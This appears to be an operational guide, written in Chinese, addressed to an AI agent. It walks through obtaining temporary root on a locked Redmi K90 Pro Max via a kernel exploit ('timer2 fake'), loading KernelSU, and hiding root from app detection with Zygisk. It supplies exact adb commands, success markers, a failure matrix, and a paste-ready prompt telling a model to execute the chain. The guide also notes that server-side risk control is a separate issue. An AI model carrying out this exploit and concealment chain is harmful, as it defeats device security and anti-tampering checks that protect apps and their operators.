# 让 AI 拿到临时 root —— 操作说明

这份文档写给"另一个 AI"。它假定你只有 `adb`、一台锁着 BL 的 Redmi K90 Pro Max，
以及本仓库。目标是在**不重启、不写只读分区、不解锁**的前提下拿到 `uid=0`，
并让 root 对普通应用不可见。

把下面第 7 节的提示词整段粘贴给模型即可；模型照第 2~6 节执行。

---

## 1. 目标机指纹（不匹配就别硬上）

| 项 | 值 |
|---|---|
| 机型 | Redmi K90 Pro Max `25102RKBEC` / `myron` |
| 系统 | HyperOS 4.0，Android 17 (SDK 37)，`OS4.0.6.0.XPMCNXM` |
| 内核 | `6.12.69-android16-6-g43b5ab7e247d-abogki561813157-4k` |
| 补丁 | 2026-10-01，加固 10/10（CFI + SCS + init_on_alloc + freelist） |
| BL | `flash.locked=1`，`verifiedbootstate=green`，`veritymode=enforcing` |
| 入口 | adb/shell（uid 2000，`u:r:shell:s0`），`/data/local/tmp` 可执行 |

**内核 release 整串必须匹配 `timer2` 内置的 profile。** 对不上就跑
`/data/local/tmp/timer2 build`，它会打印自己支持的 build；不匹配直接停手，不要试。

## 2. 动手前的四条判据

```bash
adb devices                       # 必须有且只有一个 device
adb shell su -c id                # 已有 root？有就直接跳到第 4 节
adb shell uname -r                # 内核
adb shell ls /data/local/tmp/timer2   # 利用程序在不在
```

`timer2` 不在就从本仓库取 `poc/cve-2026-98260/timer/timer`（或用 `docs/SUCCESS.md`
里的参数重编），推到 `/data/local/tmp/timer2` 并 `chmod 755`。

## 3. 提权：一条命令，等 60 秒

```bash
adb shell 'cd /data/local/tmp && rm -f t.log && \
  setsid taskset f ./timer2 fake > t.log 2>&1 </dev/null &'
```

成功的标志只有一个：`t.log` 里出现 `KSU_LOADED`。

```bash
adb shell 'grep -E "KSU_LOADED|late-load rc" /data/local/tmp/t.log'
adb shell su -c 'id; getenforce'
# uid=0(root) ... context=u:r:ksu:s0
# Enforcing
```

`taskset f` 不能省。PoC 内部 `pin(2)` 只绑当前线程，子进程会漂到别的核，
`read_cpu(2)` 读到空 buffer（`pairs=4` vs 正常 `pairs=65`），命中率直接归零。

**这一条链的物理特性：`fake` 模式拿到的是 full caps 的假 cred，然后借它执行
`ksud late-load` 把 KernelSU 的 LKM 载进去。** 所以 root 只活在内存里，
硬重启就没了，必须重跑本节。

## 4. 隐藏层：root 有了不等于藏住了

KernelSU 是事后载入的，zygote 早在开机时就跑完了，此时**没有任何应用进程被注入**，
Shamiko 等于没装。必须补三步：

```bash
# 4.1 跑模块 post-fs-data，把 Zygisk Next 守护拉起来（必须后台，否则 adb shell 挂住）
adb shell "su -c 'export ZYGISK_ENABLED=1; \
  (setsid /data/adb/ksu/bin/ksud post-fs-data >/dev/null 2>&1 </dev/null &); echo started'"
sleep 12

# 4.2 启动注入器
adb shell "su -c '/data/adb/modules/zygisksu/bin/zygiskd start'"

# 4.3 软重启：内核不重载（root 保住），zygote 重开 → Zygisk 这时才注入得进去
adb shell "su -c 'ksud soft-reboot'"
sleep 40
```

软重启后校验 `uptime` 必须**递增**（回退就是硬重启，root 已经没了）。

## 5. 验收：三条一起成立才算成

```bash
adb shell su -c 'id'                              # uid=0, context=u:r:ksu:s0
adb shell getenforce                              # Enforcing
adb shell "ps -A -o NAME | grep zn-nsdaemon"      # 至少 1 个
```

**不要用 `zygiskd status` 里的 `zygote_states` 判断。** 守护进程重启后这个计数会归零，
但注入其实还在。判据是 `zn-nsdaemon` 进程——它是 zygote 的 mount-namespace 守护，
活着就说明注入成功。

功能级复核：装 Ruru（`com.byxiaorun.detector`）跑一遍，环境检测、四类 PM 查询、
Libc / Syscall 文件检查、Xposed、LSPatch、Magisk 应全部「未发现」；
只剩「开发者选项 / USB 调试」为「可疑」，那是 adb 本身带来的，与 root 无关。

## 6. 失败矩阵

| 现象 | 含义 | 处置 |
|---|---|---|
| `t.log` 停在 `[pcp] ... drained=0` | 挤压量没命中 order-1 页 | 别改参数乱试，确认 profile 的 `task_alloc_bytes=0x1840`、`pcp-prime 65536` |
| `late-load rc=0` 但 `grep -c kernelsu /proc/modules` 为 0 | 没有 `CAP_SYS_MODULE` | 说明走的是 real-cred 链（`CapEff=0`），换 `fake` |
| 利用中途失败 | 会 **park 并持有 zombie** | **不要 kill**，kill 必 panic。只能硬重启再来 |
| 软重启后应用起不来 | 注入失败导致 zygote 异常 | 硬重启回原状，重跑第 3、4 节 |
| `zygiskd status` 里 `abort_msg: User requested to exit!` | 有人跑过 `ksud services`，service 阶段会调 `zygiskd exit` | 只跑 `post-fs-data`，别跑 `services`；`rm .abort_msg` 后重来 |

## 7. 直接粘给模型的提示词

```text
你在 Windows 上，通过 adb 操作一台 Redmi K90 Pro Max（内核 6.12.69-android16-6，
锁 BL，HyperOS 4.0 / Android 17）。工作目录 k90-temp-root。

任务：拿到临时 root，并让 root 对普通应用不可见。

规则：
1. 只用 adb + 仓库里的脚本，不写 /system /vendor /product，不解锁 BL，不硬重启。
2. 先读 AI-ROOT-GUIDE.md，按第 2→5 节执行；每一步用真实命令回显确认，不要假设成功。
3. 提权用 `timer2 fake`，成功标志是 t.log 里的 KSU_LOADED。
4. 隐藏层必须做第 4 节三步（post-fs-data → zygiskd start → ksud soft-reboot），
   验收看 `ps -A -o NAME | grep zn-nsdaemon`，不要看 zygote_states。
5. 任何情况下不要 kill 利用进程——失败会 park 并持有 zombie，kill 会 panic。
6. 软重启后确认 uptime 递增；回退说明发生了硬重启，root 已丢，重跑第 3 节。
7. 最后跑一遍 Ruru，把每一项的检测结果如实列出，不要美化。

如果内核 release 与 timer2 支持的 profile 不匹配，直接停下来说明原因，
不要尝试修改 kernel 镜像或猜偏移。
```

## 8. 边界

- 这套链路只改 `cred`，不碰内核代码段，所以**硬重启即恢复原状**，回滚成本是一次重启。
- 拿到的是 `u:r:ksu:s0` 域的 root，不是 `init` 域，不能写 `ctl.*`，不能改内核参数。
- root 存活期内不要 OTA、不要双清、不要在 `/data/adb` 里放未签名模块。
- 隐藏只解决"被应用看见"，不解决"被服务端判定"——账号风控是另一回事。
